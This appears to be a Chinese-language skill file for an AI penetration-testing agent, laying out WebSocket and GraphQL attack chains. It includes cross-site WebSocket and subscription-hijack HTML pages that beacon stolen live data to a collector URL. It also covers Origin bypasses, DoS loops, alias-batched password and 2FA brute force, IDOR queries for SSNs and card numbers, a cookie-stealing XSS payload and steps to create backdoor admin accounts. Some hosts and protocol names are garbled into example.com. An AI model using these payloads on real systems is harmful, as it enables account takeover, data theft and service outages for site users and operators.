---
name: websocket-graphql-attack
description: "WebSocket+GraphQL攻击 v1.0 — WebSocket: CSWSH跨站劫持/Origin绕过/消息注入/DoS/会话劫持 → GraphQL: introspection→Schema→深度查询→别名批量绕过限速→字段级IDOR → WebSocket+GraphQL组合攻击(Subscriptions劫持+实时数据窃取+订阅注入)"
metadata: 
  node_type: memory
  related: 
    - - - pentest-complete-master
    - - - vulnerability-chaining-master
    - - - cross-skill-chain-trigger
    - - - websocket-attack-skill
    - - - graphql-attack-skill
    - - - spa-frontend-conquest-skill
  type: project
  originSessionId: 74682b14-a20a-4700-8e68-13dde76342ed
---

# WebSocket+GraphQL 攻击 v1.0 — 双向通信劫持到数据接口全量提取

## Why (为什么需要这个Skill)

现有技能(websocket-attack-skill/graphql-attack-skill)各自覆盖了WebSocket和GraphQL的独立攻击面，但缺少三个关键能力：
1. **WebSocket GraphQL Subscriptions劫持**：GraphQL的Subscription走WebSocket，但现有WebSocket攻击未覆盖Subscription特定攻击面
2. **GraphQL+WebSocket组合攻击断层**：GraphQL做数据查询+WebSocket做实时推送的架构下，组合攻击链(CSWSH窃取Subscription→实时数据窃听)未被覆盖
3. **Subscription注入和实时数据投毒**：GraphQL mutation触发subscription时，payload投毒导致所有订阅者被攻击

本Skill补全：
- WebSocket全攻击矩阵(CSWSH/Origin绕过/消息注入/DoS/会话劫持+PoC)
- GraphQL全攻击矩阵(introspection/别名/深度/IDOR/Batch)
- WebSocket GraphQL Subscriptions特定攻击(劫持/窃听/投毒/DoS)
- WebSocket+GraphQL组合攻击链(3种协同场景)
- 实时数据管道投毒

---

## How to apply (如何应用)

### 阶段1: WebSocket攻击矩阵 (45秒)

#### [1.1] WebSocket发现与枚举

```bash
# Chrome MCP发现WebSocket:
# 1. Network面板 → list_network_requests → filter "101 Switching Protocols"
# 2. evaluate_script → 扫描JS源码:
document.querySelectorAll('script').forEach(s => {
  let m = s.textContent.match(/new\s+WebSocket\(['"]([^'"]+)['"]/g);
  if(m) console.log(m);
});
# 3. 常见WS端点路径爆破:
# /ws /wss /websocket /socket /example.com /sockjs /stomp /signalr /chat /notification
```

#### [1.2] CSWSH跨站WebSocket劫持 (核心)

```python
# CSWSH PoC生成器 (HTML)
CSWSH_POC_TEMPLATE = """
<!DOCTYPE html>
<html>
<body>
<script>
// 替换为目标WS端点
var target_ws = "wss://example.com/ws/notifications";
var attacker_oob = "https://example.com/collect";

function attemptCSWSH() {
    var ws = new WebSocket(target_ws);

    ws.onopen = function() {
        // 发送恶意消息 — 尝试订阅高权限频道
        ws.send(JSON.stringify({
            type: "subscribe",
            channel: "admin_notifications",
            token: ""  // 有些系统Cookie自动携带, 不需要token
        }));
    };

    ws.onmessage = function(event) {
        // 窃取实时数据 → 发送到攻击者服务器
        var img = new Image();
        img.src = attacker_oob + "?data=" + btoa(JSON.stringify(event.data));
    };

    ws.onerror = function(e) {
        // 触发error时的信息泄露利用
        new Image().src = attacker_oob + "?error=" + btoa(e.message || "unknown");
    };
}

// 自动重试 (WebSocket连接可能延迟)
setTimeout(attemptCSWSH, 500);
setTimeout(attemptCSWSH, 1000);
setTimeout(attemptCSWSH, 2000);
</script>
</body>
</html>
"""
```

#### [1.3] Origin头绕过矩阵 (6种技法)

```bash
# Origin验证绕过 — 每种都试
# 原始Origin: https://example.com

# 技法1: Origin: null (iframe sandbox)
<iframe sandbox="allow-scripts" src="poc.html"></iframe>

# 技法2: Origin: https://example.com (子域名混淆)
# 注册target.example.com → 请求

# 技法3: Origin: https://example.com (完全不同的域 → 但有些实现不验证)

# 技法4: 删除Origin头
# WebSocket请求中没有Origin头 → 有些框架默认接受

# 技法5: Origin: https://example.com (大小写变异)
# 有些实现做精确字符串比较而非域名解析

# 技法6: Origin: file:// (本地文件)
# 利用本地文件打开 → Origin=file:// → 部分框架允许

# 验证: Burp WS改Origin → Connect → 101=漏洞
```

#### [1.4] WebSocket消息注入与协议滥用

```bash
# 消息格式识别 — 确定WS协议:
# JSON: {"action":"send","data":"..."}
# STOMP: SEND /destination/chat \n\nmessage
# example.com: 42["event",{data:"..."}]
# SignalR: {"H":"hub","M":"method","A":["args"]}

# JSON注入:
# 改action/event类型 → 触发非预期功能
# 注入特殊字符 → JSON.parse崩溃 → 泄露后端代码
# 批量消息 → 服务端队列溢出

# 协议栈遍历:
# 对每个WS消息:
#   1. 改action/event为admin/system/debug/内部名称
#   2. 增加字段 (role:admin,admin:true,is_admin:1)
#   3. 改ID/UID为其他用户 → IDOR
#   4. 传入超大数据 → DoS
```

#### [1.5] WebSocket会话劫持

```bash
# 场景: WS握手携带Cookie → Cookie泄露即可劫持WS会话

# 窃取Cookie方式:
# 1. XSS → document.cookie
# 2. HTTP Downgrade → 中间人窃取
# 3. subdomain → Cookie共享 → subdomain XSS

# 利用:
# 1. 拿到Cookie → Burp WS History找到ws端点
# 2. 用chrome evaluate_script测试:
new WebSocket("wss://example.com/ws", ["Bearer", "STOLEN_TOKEN"])
# 3. 连接成功 → 发送subscribe消息 → 窃听实时数据

# WebSocket连接复用:
# 如果一个token/Bearer可以开多个WS连接:
# 开100个WS连接 → 每个订阅不同频道 → 全量数据并行收集
```

#### [1.6] WebSocket DoS (资源耗尽)

```bash
# 技法1: 慢发送(大量小消息)
for i in {1..10000}; do
  ws.send('{"ping":"' + 'A'.repeat(1024) + '"}')
done

# 技法2: 快速连接耗尽
for i in {1..1000}; do
  new WebSocket("wss://example.com/ws")
done

# 技法3: 超大消息
ws.send('A'.repeat(10 * 1024 * 1024))  # 10MB

# 技法4: 协议栈混淆
# 发送非法WebSocket帧(0x0,0xFF,0xFE) → 服务端解析崩溃
# 发送分片帧但永不结束 → 内存耗尽
```

---

### 阶段2: GraphQL攻击矩阵 (45秒)

#### [2.1] GraphQL发现 + 内省逃逸

```bash
# 端点枚举
curl -H "Content-Type: application/json" -d '{"query":"{__typename}"}' \
  https://example.com/graphql
curl -H "Content-Type: application/json" -d '{"query":"{__typename}"}' \
  https://example.com/gql
curl -H "Content-Type: application/json" -d '{"query":"{__typename}"}' \
  https://example.com/api/graphql

# 内省查询 (标准)
{"query":"{__schema{types{name fields{name type{name kind}}}}}"}

# 内省绕过 — 当内省禁用时:
# 1. Fragment绕过
query{__typename}
fragment on Query{__schema{types{name}}}
# 2. 别名绕过
query{q1:__schema{q1:types{q1:name}}}
# 3. 换行/空白绕过
query{%0A__schema%0A}
# 4. 字段建议泄露 (发送错误的字段名 → 错误消息建议相似字段)
query{users{emil}}  → 报错: "Did you mean 'email', 'emails'?"
# 5. 深度字段枚举 (从已知字段开始逐步递归)
```

#### [2.2] 别名批量绕过速率限制 (★★★★★ 最致命)

```graphql
# 单请求100次登录尝试 — 绕过login rate limit
mutation {
  a1: login(input:{username:"admin",password:"pass1"}) { token }
  a2: login(input:{username:"admin",password:"pass2"}) { token }
  # ... 100个别名
  a100: login(input:{username:"admin",password:"pass100"}) { token }
}

# 别名爆破OTP/2FA验证码 (0000-9999 = 10000次单请求)
mutation {
  v1: verify2fa(userId:1,code:"0001"){success}
  v2: verify2fa(userId:1,code:"0002"){success}
  # ...
  v99: verify2fa(userId:1,code:"0099"){success}
}

# 别名批量IDOR (单请求遍历100个用户数据)
query {
  u1: user(id:1){email phone creditCard}
  u2: user(id:2){email phone creditCard}
  # ...
  u50: user(id:50){email phone creditCard}
}
```

#### [2.3] 深度/宽度嵌套 → DoS + 数据泄露

```graphql
# 深度攻击 (循环嵌套25层)
query {
  u1: user(id:1) {
    posts { author { posts { author { posts { author {
      posts { author { posts { author {
        name email
      } } } }
    } } } } }
  }
}

# 宽度攻击 (单层1000个字段)
query {
  user(id:1) {
    ___typename
    a1:id a2:name a3:email a4:phone a5:address
    # ... 重复字段 → 单字段名变异1000次
  }
}

# 并发生成 (多请求同时深度嵌套)
# 10个WebSocket连接 → 每个同时发深度嵌套查询 → 服务端CPU耗尽
```

#### [2.4] 字段级IDOR + BOLA (GraphQL特有的越权)

```graphql
# 水平越权 — 改ID查别人数据
query { user(id: 3) { email phone ssn } }
query { order(id: 102) { userId cardNumber amount } }

# 垂直越权 — 查管理员字段
query { users { password passwordHash role isAdmin } }

# 嵌套IDOR — 跨对象关系越权
query {
  organization(id: 2) {  # 其他组织的ID
    name
    users { email role }
    billing { cardNumber plan }
  }
}

# 条件参数注入
query {
  searchUsers(criteria: {role: "admin"}) { email role }
  # 改成:
  searchUsers(criteria: {role: "admin", password__notnull: true}) { email password }
}

# GraphQL特有的IDOR:
# graphql通过关联关系可以"跳转"到其他对象
# User → Post → Comment → Post(不同的Comment的作者是其他人) → Author → User
query {
  user(id: 1) {
    comments { post { author { email } } }  # 从user1的评论→文章→作者的email
  }
}
```

#### [2.5] GraphQL CSRF绕过

```graphql
# Content-Type: application/json 被CORS保护 → 但以下可绕过:

# 绕过1: Content-Type: application/x-www-form-urlencoded
query=%7B__typename%7D&variables=%7B%7D

# 绕过2: Content-Type: text/plain
POST /graphql HTTP/1.1
Content-Type: text/plain

{"query":"{__typename}"}

# 绕过3: GET请求
GET /graphql?query={__typename} HTTP/1.1

# 绕过4: 跨域表单提交 (利用form action)
<form action="https://example.com/graphql" method="POST">
  <input type="hidden" name="query" value="mutation{createAdminUser(input:{...})}">
  <input type="submit">
</form>
```

#### [2.6] GraphQL Batching暴力枚举

```bash
# 有些GraphQL实现支持batch请求 → 数组格式
# 单请求多个独立queries → 绕过速率限制

# Batch query:
[
  {"query":"mutation{login(pass:\"pass1\"){token}}"},
  {"query":"mutation{login(pass:\"pass2\"){token}}"},
  {"query":"mutation{login(pass:\"pass3\"){token}}"},
  # ...
]

# Batch exhaust (资源耗尽):
# 1000个mutation同时请求 → 每个创建管理员
# 效果: 数据库连接池耗尽
```

---

### 阶段3: WebSocket + GraphQL Subscriptions攻击 (★★★★★ 新攻击面)

#### [3.1] GraphQL Subscriptions发现

```graphql
# Subscription = GraphQL通过WebSocket的实时推送
# 内省查询中搜索 subscription 类型:
{
  __schema {
    subscriptionType {
      name
      fields { name type { name kind } }
    }
  }
}
```

#### [3.2] Subscription劫持 (CSWSH变种)

```python
# 场景: GraphQL Subscription通过WebSocket实现
# 攻击: CSWSH → 让受害者浏览器打开恶意页面 → 受害者WebSocket订阅实时数据 → 窃听

SUBSCRIPTION_HIJACK_POC = """
<!DOCTYPE html>
<html>
<body>
<script>
// 目标: GraphQL Subscription endpoint (通常是WebSocket)
var wsEndpoint = "wss://example.com/graphql";
var collector = "https://example.com/collect";

var ws = new WebSocket(wsEndpoint);

ws.onopen = function() {
    // 初始化GraphQL协议 (有些需要connection_init)
    ws.send(JSON.stringify({type: "connection_init", payload: {}}));

    // 监听所有对话的所有消息
    ws.send(JSON.stringify({
        id: "1",
        type: "subscribe",
        payload: {
            query: `
                subscription {
                    messageSent(roomId: "*") {  # 尝试通配符
                        content
                        from
                        timestamp
                    }
                    userStatusChanged {
                        userId
                        status
                    }
                    adminNotification {
                        type
                        data
                    }
                }
            `
        }
    }));
};

ws.onmessage = function(event) {
    var data = JSON.parse(event.data);
    if (data.type === "data") {
        // 实时数据窃取
        new Image().src = collector + "?d=" + btoa(JSON.stringify(data.payload.data));
    }
};
</script>
</body>
</html>
"""
```

#### [3.3] Subscription注入 (实时数据投毒)

```python
# 场景: GraphQL mutation修改数据 → subscription通知所有订阅者
# 攻击: mutation中注入恶意payload → 所有订阅者收到恶意数据 → 触发XSS/客户端攻击

# 投毒链:
# 1. 发现mutation: createComment(input: {content: String!, postId: ID!})
# 2. 发现subscription: commentAdded(postId: ID!): Comment
# 所有订阅了commentAdded的用户实时收到新评论

# 投毒Payload:
mutation {
  createComment(input: {
    postId: 1,
    content: "<script>document.location='https://example.com/?c='+document.cookie</script>"
  }) { id }
}

# 收到subscription的客户端如果直接innerHTML渲染评论内容 → XSS
# 即使客户端安全渲染 → 数据注入导致用户看到恶意内容 → 钓鱼/社工
```

#### [3.4] Subscription无授权数据通道

```graphql
# 场景: Subscription缺少鉴权 → 任何建立了WS连接的用户都能订阅敏感实时数据

# 测试: 不传token/cookie → 尝试订阅敏感subscription:
subscription {
  allOrders { id customerId amount cardNumber }
  allTransactions { from to amount }
  errorLogs { message stackTrace }
  auditLogs { userId action ip }
}

# 验证: 返回数据 = 未授权subscription
# 利用: 开1个订阅=持续窃听 → 所有后续操作泄露
```

#### [3.5] Subscription DoS

```graphql
# 技法1: 大量Subscription订阅
# 开100个ws连接 → 每个订阅不同参数 → 服务端维护100个cursor → 内存耗尽

# 技法2: 递归Subscription
subscription {
  userUpdated(id: 1) {
    ... on User {
      friends {
        userUpdated(id: 1) {  # 循环递归
          name
        }
      }
    }
  }
}

# 技法3: Subscription速率滥用
# mutation批量创建事件 → 每个事件触发subscription通知
# 如果mutation没有速率限制 → 创建10000个事件 → 所有订阅者收到10000次推送
mutation { createEvents(count: 10000) { id } }
```

---

### 阶段4: WebSocket + GraphQL 组合攻击链

#### [4.1] 三连环组合攻击

```bash
# 连环1: CSWSH → 受害者WebSocket连接
# 连环2: Subscription劫持 → 窃听实时数据
# 连环3: 结合alias批量mutation → 修改数据

# 攻击流程:
# Step1: 发现GraphQL Subscription通过WebSocket
# Step2: CSWSH测试 → Origin可绕过 → 构造恶意页面
# Step3: 被攻击者访问恶意页面 → 后台自动:
#   a. 开WS连接 → connection_init → subscribe adminNotification
#   b. 同时发alias批量mutation → 改admin权限/创后门账号
#   c. 窃取subscription实时数据 → 发到攻击者服务器
# Step4: 批量IDOR → 用alias 50个ID同时查询

# [4.2] WebSocket + GraphQL 全管道管线

# Phase 1: WebSocket发现
#   ↔ 扫描JS/流量 → 找到WS端点 → 建立连接 → 协议识别
# Phase 2: GraphQL发现
#   ↔ 检查WS消息是否含graphql payload → introspection → 全schema提取
# Phase 3: Subscription检测
#   ↔ introspection查找subscriptionType → 枚举所有subscription字段
# Phase 4: 鉴权绕过
#   ↔ CSWSH测试 → Origin绕过 → 无token连接测试
# Phase 5: 数据窃取
#   ↔ 订阅所有可访问的subscription → 实时数据外带
# Phase 6: 数据投毒
#   ↔ mutation注入恶意payload → 供应链攻击所有订阅者
# Phase 7: DoS
#   ↔ 大量subscription + alias批量mutation → 服务端过载
```

#### [4.3] 检测管线自动化

```python
# websocket_graphql_pipeline.py — 自动检测管线

def detect_ws_graphql_attack_chain(target_url):
    results = {}

    # Phase 1: WS端点发现
    ws_endpoints = find_ws_endpoints(target_url)
    results["ws_endpoints"] = ws_endpoints

    for ws_url in ws_endpoints:
        # Phase 2: 协议识别
        protocol = identify_ws_protocol(ws_url)
        results[f"{ws_url}_protocol"] = protocol

        if "graphql" in protocol.lower() or "graphql-ws" in protocol.lower():
            # Phase 3: CSWSH测试
            cswsh_ok = test_cswsh(ws_url)
            results[f"{ws_url}_cswsh"] = cswsh_ok

            if cswsh_ok:
                # Phase 4: Subscription枚举
                subs = enumerate_subscriptions(ws_url)
                results[f"{ws_url}_subscriptions"] = subs

                # Phase 5: 数据窃听
                for sub in subs:
                    data = subscribe_and_listen(ws_url, sub, duration=10)
                    if data:
                        results[f"{ws_url}_sub_{sub.name}"] = data[:5]

    return results
```

---

### 阶段5: 实时数据管道投毒 (供应链攻击)

```bash
# [5.1] Subscription投毒场景
# 场景: 聊天系统/协作平台/监控系统/通知系统
# 攻击: mutation投毒 → 所有订阅者收到恶意数据

# 具体攻击:
# 1. 实时聊天 — 注入恶意链接 → 所有对话成员收到 → 鱼叉式钓鱼
# 2. 实时协作 — 注入恶意文档内容 → 所有协作者收到 → XSS/RCE
# 3. 实时监控 — 注入虚假告警 → 运维人员误操作 → 关闭真正告警
# 4. 证券交易 — 注入虚假行情 → 高频交易误判 → 经济损失

# [5.2] 供应链投毒自动化
def subscription_poisoning_test(ws_url, mutation_query, poison_payload):
    """测试Subscription数据投毒"""
    # Step1: 开一个subscription监听
    listener_ws = connect_ws(ws_url)
    listener_ws.send(subscribe_query)
    # Step2: 发mutation投毒
    attacker_ws = connect_ws(ws_url)
    attacker_ws.send(mutation_query.replace("INJECT", poison_payload))
    # Step3: 检查listener是否收到投毒数据
    received = listener_ws.receive(timeout=5)
    return poison_payload in received if received else False
```

---

## 信号表

| 信号 | 触发动作 | 优先级 | 备注 |
|------|---------|--------|------|
| JS含`new WebSocket()`/`ws://`/`wss://` | 提取WS端点→协议识别→CSWSH测试 | P0 | Chrome Network+JS提取 |
| 响应码`101 Switching Protocols` | 追踪WebSocket History→消息格式分析 | P0 | 确认WS连接成功 |
| WS消息含JSON结构 | 解析JSON→识别action/event/type→注入测试 | P1 | JSON WS最易攻击 |
| WS消息含`type:"connection_init"` | GraphQL Subscriptions协议→开始内省枚举 | P0 | graphql-ws/subscriptions-transport-ws |
| WS消息含`type:"subscribe"` | 提取subscription payload→复制测试 | P0 | 枚举可订阅的所有频道 |
| Origin头验证缺失/可绕过 | 构造CSWSH PoC→受害者浏览器劫持 | T0 | WS唯一安全机制=Origin |
| WS无任何认证(Cookie/Token) | 未授权WebSocket→直接订阅所有频道 | T0 | 不需要任何凭证 |
| WS Cookie携带但SameSite=None | CSWSH高危→跨站WebSocket连接 | T0 | Cookie自动发送 |
| WS消息含admin/management/system | 尝试提权订阅→管理员频道 | P0 | 权限分离测试 |
| WS连接握手无CSRF Token | 全量WS端点CSWSH可实施 | P0 | 缺少CSRF保护 |
| WS消息action/event可枚举 | fuzz所有已知action名→发现隐藏功能 | P1 | JS中搜索已知事件名 |
| WS连接数不受限 | WS DoS→100并发连接测试 | P2 | 连接池耗尽 |
| 发现`/graphql`/`/gql`/`/graph` | 内省查询→全schema提取 | P0 | 并行走WebSocket路径 |
| GraphQL内省成功 | 枚举queries/mutations/subscriptions | P0 | 全量复制schema |
| GraphQL内省禁用 | 字段建议泄露+fragment绕过+别名绕过 | P1 | 三步逃逸法 |
| GraphQL别名批量可用 | 100个别名单请求→绕过速率限制 | T0 | 登录爆破/OTP爆破/IDOR批量 |
| GraphQL返回数据含`password`/`ssn`/`card`字段 | 字段级IDOR→越权提取全量敏感数据 | P0 | GQL特有的嵌套越权 |
| GraphQL mutation修改数据+subscription推送 | 数据投毒链→mutation注入XSS payload | P0 | 订阅者被交叉攻击 |
| GraphQL depth限制弱(>10层) | 深度嵌套DoS→服务端CPU过载 | P2 | 循环查询 |
| GraphQL回应错误信息含堆栈/query/路径 | 错误信息泄露→schema字段枚举 | P1 | 利用错误提示补全schema |
| GraphQL支持batch请求(数组格式) | 批量mutation→数据库连接池耗尽 | P1 | 1000个mutation同时执行 |
| Subscription含`*`/`all`/`any`通配符 | 通配符订阅→全量实时数据窃取 | T0 | 权限隔离失效 |
| Subscription Topic可枚举(ID递增) | 遍历订阅所有Topic→全量实时数据 | P0 | IDOR for subscriptions |
| WebSocket+GraphQL同时存在 | 启动全组合攻击链管线 | P0 | 1+1>2的攻击效果 |
| SPA应用含Apollo/Relay/urql | 客户端GQL缓存→存储提取→Apollo DevTools | P1 | browser-storage-inspector |

---

## 工具链

```bash
# WebSocket攻击
- Chrome MCP evaluate_script:   JS提取WS端点
- Burp WebSockets History:      WS流量捕获
- wscat:                        命令行WS客户端
- python websocket-client:      WS PoC构造

# GraphQL攻击
- graphql-playground:           交互式GQL查询
- clairvoyance:                 内省禁用逃逸
- inql:                         Burp插件 → GQL扫描
- graphql-ide:                  GQL IDE
- python gql:                   自动GQL攻击

# 组合攻击
- python ws_gql_pipeline.py:    WS+GQL全自动检测管线
- html cswsh_poc.html:          CSWSH PoC模板
- python subscription_hijack.py: Subscription劫持
- python subscription_poison.py: 实时数据投毒测试
```
